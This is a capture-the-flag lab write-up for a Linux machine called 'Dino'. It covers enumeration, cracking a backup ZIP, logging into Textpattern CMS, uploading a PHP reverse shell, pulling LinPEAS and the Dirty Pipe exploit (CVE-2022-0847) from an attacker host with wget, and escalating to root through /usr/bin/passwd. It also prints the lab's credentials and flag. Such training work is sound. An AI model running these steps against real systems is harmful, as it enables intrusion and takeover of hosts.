DINO – Cybersecurity Lab

** Overview **

Dino is a hands-on Linux penetration testing lab focused on network enumeration, web directory discovery, backup file analysis, password cracking, Content Management System (CMS) exploitation, reverse shell access, Linux privilege enumeration, and privilege escalation through the Dirty Pipe vulnerability (CVE-2022-0847).

The objective was to identify exposed services, discover a publicly accessible backup directory, extract credentials from a password-protected ZIP archive, obtain access to the Textpattern CMS, upload and execute a PHP reverse shell, gain initial access as the www-data user, investigate the Linux kernel version, identify the Dirty Pipe vulnerability, and obtain root access.

** Objectives **

- Identify open ports and running services.
- Perform network and service version enumeration.
- Discover hidden web directories using DIRB.
- Identify the Textpattern CMS installation.
- Enumerate the backup directory and discover ZIP archives.
- Extract password hashes using Zip2John.
- Crack ZIP archive passwords using John the Ripper.
- Extract valid Textpattern CMS credentials.
- Authenticate to the Textpattern administration panel.
- Prepare and upload a PHP reverse shell.
- Obtain initial shell access as www-data.
- Perform Linux privilege enumeration using LinPEAS.
- Identify the Linux kernel version.
- Search for kernel vulnerabilities using SearchSploit.
- Identify the Dirty Pipe vulnerability (CVE-2022-0847).
- Transfer and compile the exploit on the target.
- Perform privilege escalation through a vulnerable SUID binary.
- Obtain root access and retrieve the final flag.

** Lab Information **

| Detail | Information |
|---|---|
| Machine Name | Dino |
| Hostname | Dino |
| Target IP | 10.10.10.6 |
| Operating System | Linux (Ubuntu) |
| Domain | N/A |
| CMS Username | puppet |
| CMS Password | jgp4jnH7hVtA4Gu |
| ZIP Password | cassandra |
| Initial Access | Textpattern CMS File Upload |
| Initial Shell User | www-data |
| SSH Port | 2220 |
| Web Port | 9000 |
| Main Services | SSH, HTTP |
| Web Server | Apache 2.4.7 |
| CMS | Textpattern |
| Kernel Version | 5.11.0 |
| Privilege Escalation | Dirty Pipe (CVE-2022-0847) |
| Vulnerable SUID Binary | /usr/bin/passwd |
| Final Access | Root |

** Tools Used **

- Nmap – Network and port scanning
- DIRB – Web directory enumeration
- Browser – Web application analysis
- Zip2John – ZIP password hash extraction
- John the Ripper – Password cracking
- Textpattern CMS – Web application administration
- PHP – Reverse shell preparation
- Netcat – Reverse shell listener
- Python3 – Interactive TTY shell upgrade
- LinPEAS – Linux privilege enumeration
- SearchSploit – Vulnerability research
- Dirty Pipe – Linux kernel privilege escalation analysis
- GCC – Exploit compilation
- Linux Commands – System and user enumeration

** Methodology **

### 1. Network Enumeration – Nmap

Performed an Nmap scan against the target to identify open ports and running services.

nmap 10.10.10.6
<img width="1329" height="838" alt="Screenshot 2026-12-11 175706" src="https://github.com/user-attachments/assets/c878cc79-c038-4d50-bd86-d4d2fe4cfd28" />


Identified the following open ports:

| Port | Service | Version |
|---|---|---|
| 2220/TCP | SSH | OpenSSH 6.6.1p1 |
| 9000/TCP | HTTP | Apache 2.4.7 |

Finding:

- SSH was running on a non-standard port, 2220.
- Apache HTTP Server was running on port 9000.
- The web server did not display a page title in the service scan.

### 2. Web Directory Enumeration – DIRB

Performed directory enumeration against the web server:

dirb http://10.10.10.6:9000
<img width="2234" height="1126" alt="Screenshot 2026-12-11 174911" src="https://github.com/user-attachments/assets/563e13cd-2bde-49e1-a011-b0b1f1780af7" />


Important findings:

- `/backup/` – Directory listing enabled.
- `/blog/` – Textpattern CMS installation.
- `/blog/files/` – CMS file directory.

The backup directory was identified as an interesting target because it exposed downloadable files.

### 3. Backup Directory Analysis

Accessed the backup directory:

http://10.10.10.6:9000/backup/
<img width="1668" height="672" alt="Screenshot 2026-12-11 174518" src="https://github.com/user-attachments/assets/89575246-83d5-4d87-83c6-064fd23e8b12" />

Discovered a password-protected archive:

dump.zip

Downloaded the archive for further analysis.

The ZIP archive contained a file named `password`, which required a password to extract.

### 4. ZIP Password Hash Extraction – Zip2John

Used Zip2John to extract the password hash from the archive:

zip2john dump.zip > dump_hash.txt
<img width="2450" height="124" alt="Screenshot 2026-12-11 175045" src="https://github.com/user-attachments/assets/d52c8ba9-690e-4449-89f5-69d18ac1921b" />


The extracted hash was saved for password auditing.

### 5. ZIP Password Cracking – John the Ripper

Used John the Ripper to recover the ZIP password:

john dump_hash.txt
<img width="1532" height="504" alt="Screenshot 2026-12-11 175056" src="https://github.com/user-attachments/assets/c749a2bd-1467-4e9f-bfbd-cee12f977116" />

Finding:

Successfully recovered the ZIP password:

cassandra

Extracted the archive using the recovered password:

unzip dump.zip
<img width="896" height="332" alt="Screenshot 2026-12-10 212250" src="https://github.com/user-attachments/assets/04010c39-93bf-4bc1-a4b5-96131b81e7c9" />


The extracted file contained the following credentials:

Username: puppet
Password: jgp4jnH7hVtA4Gu

These credentials were used to access the Textpattern CMS administration panel.

### 6. Textpattern CMS Authentication

Accessed the blog directory:

http://10.10.10.6:9000/blog/
<img width="2560" height="1202" alt="Screenshot 2026-12-11 174306" src="https://github.com/user-attachments/assets/65548322-ccb9-4caf-8fef-4d42db6387b2" />

Identified the application as Textpattern CMS.

Used the recovered credentials to authenticate to the 

Username: puppet
Password: jgp4jnH7hVtA4Gu

Successfully obtained access to the Textpattern administration interface.

### 7. PHP Reverse Shell Preparation

Prepared a PHP reverse shell using the Pentestmonkey PHP reverse shell script.

Configured the reverse shell with:

- Attacker IP address.
- Listening port.
<img width="2560" height="1278" alt="Screenshot 2026-12-11 174426" src="https://github.com/user-attachments/assets/5d87051f-626b-4f14-a2d0-5d019d183185" />


The reverse shell was prepared to establish a connection from the target machine back to Kali Linux.

### 8. Reverse Shell Upload – Textpattern CMS

Navigated to the Files section in the Textpattern administration panel.

Uploaded the prepared PHP reverse shell.
<img width="2560" height="1216" alt="Screenshot 2026-12-11 174247" src="https://github.com/user-attachments/assets/f9f85571-5194-4a7e-9bab-86908afc29e4" />
The uploaded file became accessible through:

http://10.10.10.6:9000/blog/files/shell.php
<img width="1612" height="870" alt="Screenshot 2026-12-11 173938" src="https://github.com/user-attachments/assets/c7e6ad8e-fb6d-47bf-a1dc-96640f4e6eec" />

This provided a way to trigger the reverse shell from the web server.

### 9. Initial Shell Access – Netcat

Started a Netcat listener on the Kali machine using the configured listening port:

nc -lvnp 9000
<img width="1790" height="416" alt="Screenshot 2026-12-11 173904" src="https://github.com/user-attachments/assets/45306b3f-4e2a-42da-ba7a-30f142ec41d5" />


Accessed the uploaded PHP reverse shell through the browser.

Finding:

- Successfully received a reverse shell connection.
- Obtained initial shell access as `www-data`.
- Identified the target hostname as Dino.
- Discovered a user named `jenny` under `/home`.

### 10. Linux Privilege Enumeration – LinPEAS

Transferred LinPEAS to the target machine for privilege enumeration.

Downloaded the script:

wget http://10.0.0.64/linpeas.sh
<img width="1996" height="1094" alt="Screenshot 2026-12-11 173734" src="https://github.com/user-attachments/assets/36af4849-2b81-479c-bf2f-86bd07f4ba9a" />

Provided execute permissions:

chmod +x linpeas.sh

Executed LinPEAS:

./linpeas.sh

Finding:

- Identified the Linux kernel version.
- Enumerated the operating system and system environment.
- Discovered available system utilities and potential privilege escalation opportunities.

The kernel version became an important finding for further vulnerability research.
<img width="2560" height="1144" alt="Screenshot 2026-12-11 173709" src="https://github.com/user-attachments/assets/6c173f91-3c7e-4e7d-903a-fb804c174cb1" />

### 11. Kernel Vulnerability Research – SearchSploit

Based on the identified Linux kernel version, searched for relevant kernel vulnerabilities.

Used SearchSploit:

searchsploit 50808.c
<img width="2554" height="1128" alt="Screenshot 2026-12-11 173627" src="https://github.com/user-attachments/assets/7bad8553-3b86-4c74-bec3-5c0e82ee7a6c" />

Identified the following vulnerability:

Linux Kernel 5.8–5.16.11 – Local Privilege Escalation (Dirty Pipe)

Vulnerability information:

- Vulnerability Name: Dirty Pipe
- CVE: CVE-2022-0847
- Affected Component: Linux Kernel
- Target Kernel: 5.11.0

The identified kernel version matched the affected version range.

### 12. Dirty Pipe Exploit Transfer

Copied the identified exploit source code to the working directory and hosted it using a local HTTP server.

Started the HTTP server on Kali:

python3 -m http.server 80

Downloaded the exploit source code onto the target:

wget http://10.0.0.64/50808.c
<img width="1134" height="336" alt="Screenshot 2026-12-11 173409" src="https://github.com/user-attachments/assets/a72baa4f-92ab-48ec-b426-df17f5fbbea9" />

The exploit source file was successfully transferred to the target machine.

### 13. Dirty Pipe Exploit Compilation

Attempted to compile the downloaded exploit using GCC:

gcc 50808.c -o exploit

The initial compilation produced errors related to C99 variable declaration syntax.

Recompiled the source using the C99 standard:

gcc -std=c99 50808.c -o exploit
<img width="1338" height="644" alt="Screenshot 2026-12-11 173335" src="https://github.com/user-attachments/assets/a9826ae5-570c-4f27-a705-44a4c23b17b9" />

Finding:

- Successfully compiled the exploit.
- Generated an executable named `exploit`.

### 14. Privilege Escalation – Dirty Pipe

Executed the compiled exploit against the SUID binary:

./exploit /usr/bin/passwd
<img width="1016" height="268" alt="Screenshot 2026-12-11 173222" src="https://github.com/user-attachments/assets/f86ac06a-4e43-47aa-a965-34fa7bf19ad6" />

Finding:

- The exploit successfully hijacked the SUID binary.
- A root shell was spawned.
- The exploit restored the SUID binary after execution.

This demonstrated successful privilege escalation through the Dirty Pipe vulnerability.

### 15. Root Access Verification

Verified the current user identity:

whoami


Output:

root

Successfully obtained root-level access to the Dino machine.

### 16. Final Flag Discovery

Upgraded the shell to a fully interactive TTY:

python3 -c 'import pty; pty.spawn("/bin/bash")'

Navigated to the root user's directory:

cd /root

Listed the available files:

ls

Retrieved the final flag:

cat flag.txt
<img width="1308" height="368" alt="Screenshot 2026-12-11 173150" src="https://github.com/user-attachments/assets/f3e0c771-a95c-43ec-a0c8-18ce99d6a678" />

**Final Flag:**

```text
f33d3d62f1a35a72ab444fc7aee266b2
```

The final flag was successfully retrieved.

** Key Skills Demonstrated **

- Network Enumeration
- Nmap Port Scanning
- Service Version Detection
- Web Directory Enumeration
- Backup File Discovery
- ZIP Password Hash Extraction
- John the Ripper
- Password Auditing
- Textpattern CMS Enumeration
- CMS Authentication
- PHP Reverse Shell
- File Upload Analysis
- Netcat Listener Configuration
- Reverse Shell Establishment
- Linux User Enumeration
- LinPEAS
- Linux Kernel Vulnerability Research
- SearchSploit
- Dirty Pipe Vulnerability (CVE-2022-0847)
- GCC Compilation
- SUID Binary Analysis
- Linux Privilege Escalation
- Root Access Verification
- Security Documentation
